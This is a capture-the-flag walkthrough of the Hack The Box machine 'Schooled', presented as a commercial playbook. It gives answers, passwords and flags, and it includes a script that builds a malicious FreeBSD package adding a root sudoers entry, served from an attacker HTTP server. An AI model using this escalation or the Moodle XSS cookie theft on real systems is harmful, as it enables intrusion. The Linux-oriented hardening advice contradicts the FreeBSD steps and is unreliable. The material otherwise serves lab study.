# ⚡ SecLabs Playbook: Schooled

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Schooled** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Schooled` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many open TCP ports are listening on Schooled?

* **Observed Evidence / Output:** 3

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the full domain that hosts an instance of commercially available education software?

* **Observed Evidence / Output:** moodle.schooled.htb

![step_02.png](./images/step_02.png)

![step_03.png](./images/step_03.png)

> **Assessment Query / Target Milestone:** What version of Moodle is running on `moodle.schooled.htb`?

* **Observed Evidence / Output:** 3.9

![step_04.png](./images/step_04.png)

![step_05.png](./images/step_05.png)

> **Assessment Query / Target Milestone:** What is the 2020 CVE ID for a stored cross-site scripting (XSS) vulnerability in the Moodle profile?

* **Observed Evidence / Output:** CVE-2020-25627

![step_06.png](./images/step_06.png)

> **Assessment Query / Target Milestone:** What is the name of the user whose cookie can be stolen by exploiting CVE-2020-25627?

* **Observed Evidence / Output:** Manuel Phillips

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

![step_09.png](./images/step_09.png)

> **Assessment Query / Target Milestone:** What is the name of the user with access to the site administration panel?

* **Observed Evidence / Output:** Lianne Carter

![step_10.png](./images/step_10.png)

> **Assessment Query / Target Milestone:** What user is the webserver running as on Schooled?

* **Observed Evidence / Output:** www

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

![step_13.png](./images/step_13.png)

> **Assessment Query / Target Milestone:** What is the moodle user's password on the local MySQL instance?

* **Observed Evidence / Output:** PlaybookMaster2020

![step_14.png](./images/step_14.png)

> **Assessment Query / Target Milestone:** What is the jamie user's password on Schooled?

* **Observed Evidence / Output:** !QAZ2wsx

![step_15.png](./images/step_15.png)

![step_16.png](./images/step_16.png)

**Submit the flag located in the jamie user's home directory.**

* **Observed Evidence / Output:** f14692aa19ca6a2bb35c6517e8eddff4

![step_17.png](./images/step_17.png)

> **Assessment Query / Target Milestone:** What is the full path to the binary that jamie can run as any user two different ways on schooled?

* **Observed Evidence / Output:** /usr/sbin/pkg

![step_18.png](./images/step_18.png)

> **Assessment Query / Target Milestone:** What is the full URL that the `pkg` command uses to find updates?

* **Observed Evidence / Output:** http://devops.htb:80/packages

![step_19.png](./images/step_19.png)

> **Assessment Query / Target Milestone:** What file in `/etc` do members of the `wheel` group have write access on?

* **Observed Evidence / Output:** hosts

![step_20.png](./images/step_20.png)

**Submit the flag located in the root user's home directory.**

* **Observed Evidence / Output:** 8b4bc47dca8b249d44e7906544604483

```jsx
#!/bin/sh
STAGEDIR=/tmp/stage
rm -rf ${STAGEDIR}
mkdir -p ${STAGEDIR}
cat >> ${STAGEDIR}/+POST_INSTALL <<EOF
echo "Adding sudo entry..."
echo "jamie ALL=(ALL) NOPASSWD: /bin/csh" >> /usr/local/etc/sudoers
EOF
cat >> ${STAGEDIR}/+MANIFEST <<EOF
name: sudo_perms
version: "1.0"
origin: sysutils/sudo_perms
comment: "Add sudo entry"
desc: "Add sudo entry"
maintainer: maintainer@freebsd.htb
www: https://freebsd.htb
prefix: /
EOF
echo "deps: {" >> ${STAGEDIR}/+MANIFEST
pkg query " %n: { version: \"%v\", origin: %o }" portlint >> ${STAGEDIR}/+MANIFEST
pkg query " %n: { version: \"%v\", origin: %o }" poudriere >> ${STAGEDIR}/+MANIFEST
echo "}" >> ${STAGEDIR}/+MANIFEST
touch ${STAGEDIR}/plist
pkg create -m ${STAGEDIR}/ -r ${STAGEDIR}/ -p ${STAGEDIR}/plist -o .

chmod +x pkg.sh
./pkg.sh

mkdir packages
scp jamie@schooled.htb:/tmp/pkg/* packages/

sudo python3 -m http.server 80

sudo pkg update
sudo pkg install sudo_perms

sudo csh
```

![step_21.png](./images/step_21.png)

![step_22.png](./images/step_22.png)

![step_23.png](./images/step_23.png)

![step_24.png](./images/step_24.png)

![step_25.png](./images/step_25.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
